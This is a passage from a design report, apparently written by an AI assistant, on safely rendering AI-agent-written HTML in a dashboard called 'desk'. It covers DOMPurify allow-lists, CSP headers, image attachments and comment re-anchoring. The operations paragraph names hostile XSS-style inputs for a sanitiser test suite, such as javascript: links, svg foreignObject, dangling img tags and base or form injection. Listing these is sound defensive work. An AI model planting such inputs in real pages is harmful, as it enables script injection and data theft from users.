- Mermaid's default `strict` mode is an example of a declarative block language where embedded HTML is encoded, not rendered. — [Mermaid usage docs](https://mermaid.js.org/config/usage.html)

### Inferences
- Sanitised HTML: the agent already writes HTML fluently; `<details>`, tables, `<kbd>`, `<mark>` and inline SVG work with no new syntax; the model can lead with the main point and nest detail freely. Risk rests on the sanitiser and CSP, and most 2026 DOMPurify fixes were in non-default modes (`IN_PLACE`, `SAFE_FOR_TEMPLATES`, hooks), so a plain string-in, fragment-out configuration with a small allow-list sits in the best-tested part of the library.
- Markdown + custom blocks: a Markdown renderer with raw HTML disabled can't emit anything the renderer doesn't generate, so there's no sanitiser bypass class. Costs: collapsible sections and charts need custom syntax (directive blocks or fenced blocks such as ```` ```chart ````), nested structures (a table inside a collapsible inside a list) get awkward, and every new need is a frontend change.
- JSON block schema (Block Kit / Adaptive Cards style): strongest guarantees and uniform appearance; easy to validate with a schema; easy to anchor comments to block ids. Costs: verbose for prose, the agent makes schema errors, inline formatting needs a nested mini-language, and the vocabulary has to be designed and documented in the agent's prompt.
- For comment anchoring, a block-structured format has one real advantage: blocks can carry stable ids across revisions. Sanitised HTML can get most of that by letting the agent put an `id` (prefixed by the sanitiser) on top-level sections, or by desk assigning ids to top-level children.
- A sensible middle option: accept HTML, but have desk's backend or frontend parse it and re-emit only known elements (which is what an allow-list sanitiser does), and add one or two declarative custom elements handled by desk, for example `<desk-chart type="line" data="...">` or `<img data-attachment="id">`, so charts and images are data, not markup.

### Gaps
- Slack Block Kit and Microsoft Adaptive Cards documentation weren't opened this session, so there are no sourced details about their block types, limits or rendering rules.
- I found no study comparing LLM error rates when emitting HTML versus a JSON block schema.

## 7. Anchoring text-highlight comments in HTML that the agent later replaces

### Takeaway
Store several selectors per comment, as the W3C model and Hypothesis do: the quoted text with about 32 characters of prefix and suffix, plus character offsets into the update's text content, plus the revision id. Re-attach by trying exact position first and falling back to fuzzy search on the quote; when nothing matches, keep the comment and show it as detached with its original quote.

### Cited Findings
- `TextQuoteSelector` has a required `exact` and optional but recommended `prefix` and `suffix`; text is taken after stripping tags and decoding entities; if several places match, the selector matches all of them. — [W3C Web Annotation Data Model](https://www.w3.org/TR/annotation-model/)
- `TextPositionSelector` has `start` (inclusive) and `end` (exclusive) offsets into the same normalised text; it avoids copying text but "breaks easily when the source changes", so pairing it with a State is recommended. — [W3C Web Annotation Data Model](https://www.w3.org/TR/annotation-model/)
- `RangeSelector` combines a `startSelector` and `endSelector`, often XPath; `XPathSelector` and `CssSelector` address DOM nodes; `refinedBy` narrows one selector with another (for example a CSS selector for a section refined by a text quote). — [W3C Web Annotation Data Model](https://www.w3.org/TR/annotation-model/)
- `TimeState` records which version of the resource the annotation was made against (`sourceDate`, `cached`); states are processed before selectors. — [W3C Web Annotation Data Model](https://www.w3.org/TR/annotation-model/)
- Hypothesis stores three selectors per annotation: a RangeSelector (XPaths to start/end elements plus offsets), a TextPositionSelector (offsets in the whole document's text), and a TextQuoteSelector (exact text with 32-character prefix and suffix). — [Hypothesis: Fuzzy Anchoring](https://web.hypothes.is/blog/fuzzy-anchoring/)
- Hypothesis's re-attachment order: (1) range selector, verified against the quote — the fast path "if there are no changes in the document"; (2) position selector, verified against the quote — for "when the structure of the document has changed, but the text content has not"; (3) context-first fuzzy matching — fuzzy-search the prefix near the expected start and the suffix near the expected end, then accept if the text between is within a difference threshold of `exact`; (4) selector-only fuzzy matching — fuzzy search for `exact` alone. — [Hypothesis: Fuzzy Anchoring](https://web.hypothes.is/blog/fuzzy-anchoring/)
- The fuzzy search used a modified google-diff-match-patch (Bitap matching, Myers diff) (search summary only). — [Hypothesis: Fuzzy Anchoring](https://web.hypothes.is/blog/fuzzy-anchoring/)
- Apache Annotator provides JavaScript matchers for TextQuoteSelector and TextPositionSelector (search summary only). — [Apache Annotator API](https://annotator.apache.org/docs/api/modules/selector.html)

### Inferences
- XPath/CSS range selectors are the least useful for desk, because the agent regenerates the HTML and the structure changes freely. Quote + position over the update's `textContent` is the right core.
- desk has an advantage over Hypothesis: it stores every revision. So a comment can record `{update_id, revision_id, exact, prefix, suffix, start, end}` and desk can (a) always show the comment against the exact revision it was made on, and (b) attempt re-anchoring on the newest revision.
- When the agent replaces an update, three outcomes should be distinct in the UI: re-anchored exactly, re-anchored approximately (show it, flagged), and detached (list the comment under the update with its quoted text and a link to the old revision). Deleting detached comments would lose the user's feedback at the moment the agent acted on it.
- Text inside a closed `<details>` is still in the DOM, so anchoring over `textContent` works; desk should open the enclosing `<details>` when the user jumps to a comment.
- Draw highlights without altering the sanitised DOM where possible (the CSS Custom Highlight API with `Range` objects), or wrap with `<mark>` after sanitising; either way, compute offsets on the unmarked text so stored positions don't shift.
- Feed the comment back to the agent as the quote with its prefix/suffix and the section heading, since that's what the agent can locate in its own output.
- If the agent's protocol lets it keep stable `id`s on sections across revisions, a `CssSelector` for the section `refinedBy` a `TextQuoteSelector` narrows the fuzzy search and reduces wrong matches when the same phrase (for example "tests pass") appears in several sections.

### Gaps
- The 2013 Hypothesis post is the only design source read; current Hypothesis client behaviour (including how it presents "orphans") wasn't confirmed this session.
- Browser support for the CSS Custom Highlight API wasn't checked this session.
- The last ~36k characters of the W3C model page (later sections) weren't read.

## 8. Recommended design for desk

### Takeaway
Render status updates in the main document (no iframe) after sanitising them in the browser with DOMPurify against a small GitHub-style allow-list with no `style`, `class` or remote URLs in `src`; serve the dashboard with a `default-src 'none'` CSP whose `img-src` is `'self'`; and carry images as backend attachments referenced by id. Keep sandboxed iframes for a possible later "interactive block" type only.

### Cited Findings
- The pieces this design combines are each in use elsewhere: allow-list without `style`/`class` and with `details`/`summary` ([html-pipeline](https://github.com/gjtorikian/html-pipeline/blob/main/lib/html_pipeline/sanitization_filter.rb)); DOMPurify allow-list, `FORBID_ATTR`, hooks and fragment output ([DOMPurify README](https://github.com/cure53/DOMPurify/blob/main/README.md)); `default-src 'none'` with self-only sources plus `form-action`, `base-uri 'none'`, `object-src 'none'` ([OWASP CSP Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Content_Security_Policy_Cheat_Sheet.html)); no remote loads by default for agent HTML ([MCP Apps spec](https://github.com/modelcontextprotocol/ext-apps/blob/main/specification/2026-01-26/apps.mdx)); multi-selector anchoring with fuzzy fallback ([Hypothesis](https://web.hypothes.is/blog/fuzzy-anchoring/), [W3C](https://www.w3.org/TR/annotation-model/)).
- `setHTML()` isn't yet usable as the only sanitiser: no Safari support, and its default config drops `img`, `class` and reportedly `details`. — [web.dev](https://web.dev/articles/sanitizer); [MDN default config](https://developer.mozilla.org/en-US/docs/Web/API/HTML_Sanitizer_API/Default_sanitizer_configuration)

### Inferences
**Why not iframes for status updates.** The content is static (no script needed), the user must select text across it and comment, it should look like the rest of the dashboard, and there may be many updates on screen. Sanitise-and-inline serves all four; script-free iframe auto-sizing only exists in Chrome/Edge 154+. The threat an iframe would add protection against (script execution) is already covered twice, by the sanitiser and by `script-src 'self'`.

**Allow-list (DOMPurify `ALLOWED_TAGS`, explicit, not `USE_PROFILES`).**
- Text and structure: `p`, `br`, `hr`, `h1`-`h4`, `ul`, `ol`, `li`, `dl`, `dt`, `dd`, `blockquote`, `pre`, `code`, `kbd`, `samp`, `var`, `b`, `strong`, `i`, `em`, `s`, `del`, `ins`, `mark`, `small`, `sub`, `sup`, `abbr`, `time`, `span`, `div`, `figure`, `figcaption`
- Collapsibles: `details`, `summary`
- Tables: `table`, `caption`, `thead`, `tbody`, `tfoot`, `tr`, `th`, `td`, `colgroup`, `col`
- Links and images: `a`, `img`
- Inline SVG (charts only): `svg`, `g`, `path`, `rect`, `circle`, `ellipse`, `line`, `polyline`, `polygon`, `text`, `tspan`, `title`, `desc`, `defs`, `marker`, `linearGradient`, `stop`, `clipPath`
- Explicitly absent: `script`, `style`, `link`, `meta`, `base`, `iframe`, `object`, `embed`, `form`, `input`, `button`, `textarea`, `select`, `video`, `audio`, `source`, `picture`, `math`, and SVG `foreignObject`, `use`, `image`, `a`, `animate`, `animateTransform`, `animateMotion`, `set`, `filter`, `mask`, `pattern`.

**Attributes (`ALLOWED_ATTR`).** `href` (on `a` only), `src`, `alt`, `width`, `height` (on `img`), `title`, `open` (on `details`), `colspan`, `rowspan`, `scope`, `align`, `start`, `datetime`, `lang`, `dir`, `aria-label`, `aria-hidden`, `role`; for SVG: `viewBox`, `width`, `height`, `x`, `y`, `x1`, `y1`, `x2`, `y2`, `cx`, `cy`, `r`, `rx`, `ry`, `d`, `points`, `transform`, `fill`, `stroke`, `stroke-width`, `stroke-dasharray`, `stroke-linecap`, `stroke-linejoin`, `opacity`, `fill-opacity`, `stroke-opacity`, `text-anchor`, `dominant-baseline`, `font-size`, `font-weight`, `offset`, `stop-color`, `stop-opacity`, `clip-path`, `marker-end`, `marker-start`, `preserveAspectRatio`. Plus `ALLOW_DATA_ATTR: false`, `FORBID_ATTR: ['style', 'class', 'id', 'name', 'srcset', 'xlink:href']`, `SANITIZE_DOM: true`, `RETURN_DOM_FRAGMENT: true`. If section ids are wanted for anchoring, allow `id` with `SANITIZE_NAMED_PROPS: true` so they're prefixed.

**Hooks (`afterSanitizeAttributes`).**
- `img`: keep only if `src` matches `^/attachments/[A-Za-z0-9_-]+$`; otherwise replace the element with a visible placeholder ("image removed: remote URL") so the user can see something was dropped. Add `loading="lazy"` and `decoding="async"`.
- `a`: allow only `http:`, `https:`, `mailto:` (and desk-internal relative links if needed); set `target="_blank"` and `rel="noopener noreferrer"`; mark external links so the UI shows the destination host.
- SVG attributes whose value contains `url(`: allow only `url(#local-id)` fragments.
- Styling comes from desk's stylesheet applied to a container class (`.status-update table {...}`), which is why `class` and `style` aren't needed. If semantic colour is needed (pass/fail), offer a tiny fixed vocabulary, for example `data-tone="good|bad|warn"`, mapped by the hook from an allow-listed set.

**CSP (HTTP header on every desk response).**
```
Content-Security-Policy:
  default-src 'none';
  script-src 'self';
  style-src 'self';
  img-src 'self';
  font-src 'self';
  connect-src 'self';
  form-action 'none';
  base-uri 'none';
  frame-ancestors 'none';
  object-src 'none'
```
Reasoning per directive: `script-src 'self'` with no `'unsafe-inline'` means injected inline script and event handlers don't run even if the sanitiser misses them; `style-src 'self'` without `'unsafe-inline'` blocks injected `<style>` and `style` attributes (confirm against MDN, see section 3 gaps); `img-src 'self'` blocks image-URL exfiltration and dangling-markup `img` requests; `font-src`/`connect-src 'self'` close the alternative channels; `form-action 'none'` stops an injected form posting elsewhere (desk's own UI should use `fetch`, or change this to `'self'`); `base-uri 'none'` stops `<base>` re-pointing relative URLs; `frame-ancestors 'none'` stops other pages framing desk. If the frontend framework needs inline styles, use a nonce for its `<style>` elements and keep `style-src-attr 'none'`. Add `blob:` to `img-src` only if the frontend genuinely needs it.

**Image handling.**
- The agent uploads images with a backend call (for example `POST /api/attachments`, returning an id) and writes `<img src="/attachments/<id>" alt="...">`. Offer a convenience: at ingest the backend converts `data:image/png|jpeg|webp;base64,...` sources into attachments and rewrites the `src`, so agents that inline images still work and stored HTML stays small.
- The backend accepts only PNG, JPEG, WebP, GIF and SVG, checks the bytes match the declared type, caps size, and serves with the stored content type, `X-Content-Type-Options: nosniff`, and for SVG attachments also `Content-Security-Policy: sandbox; default-src 'none'; style-src 'unsafe-inline'` so opening one directly can't run script in desk's origin.
- Remote image URLs are never rendered. If the agent wants to show a remote image, it downloads it itself and uploads it; the request then comes from the agent's environment at authoring time, not from the user's browser at viewing time with data in the URL.
- Charts: default to the agent rendering a chart to PNG or SVG and uploading it (shown via `<img>`, scripting disabled). Allow inline SVG from the allow-list above for small charts where selectable text and theme colours matter. Defer Vega-Lite/Mermaid blocks until there's a clear need; if added, render Mermaid with `securityLevel: 'strict'` and treat the spec as data in a fenced/custom block, not as HTML.

**Server side.** Store the raw HTML the agent sent (for audit and so the allow-list can change later) and sanitise at render time in the browser. Optionally run nh3 with the same allow-list at ingest if the backend is Python, and reject or flag updates where sanitising removed something; a removal is a useful signal that the agent may have been prompt-injected, and desk can show "N elements removed" on the update. Bind to `127.0.0.1`, validate `Host` and `Origin` on API calls, and require a per-install token for agent posts.

**Comments.** Store `{update_id, revision_id, exact, prefix (32 chars), suffix (32 chars), start, end}` computed over the update container's text content. On a new revision: try `start`/`end` and verify against `exact`; then search for `prefix + exact + suffix`; then fuzzy-match (diff-match-patch or Apache Annotator); otherwise mark the comment detached and keep showing it with its quote and a link to the revision it was made on.

**Operations.** Pin DOMPurify and update it promptly (it had roughly monthly fixes through 2026); add a test file of hostile inputs (remote `img`, dangling `<img src='`, `<svg><foreignObject>`, `<svg><animate attributeName=href>`, `<a href="javascript:...">`, `<form action>`, `<base>`, `<style>@import`, `id="..."` clobbering of desk globals) that asserts on the sanitised output; and check the CSP in the browser's console for violations during development.

### Gaps
- desk's backend language and frontend framework aren't known to me, so the nh3 suggestion and the "no inline styles" CSP may need adjusting (some frameworks inject inline styles and need a nonce).
- The allow-list above is a proposal assembled from the cited lists; it hasn't been tested against real agent output. A sample of existing status updates should be run through it to see what gets stripped.
- Whether `style-src 'self'` alone blocks `style` attributes in all current browsers, or `style-src-attr 'none'` should be stated explicitly, should be confirmed on MDN (not opened this session).
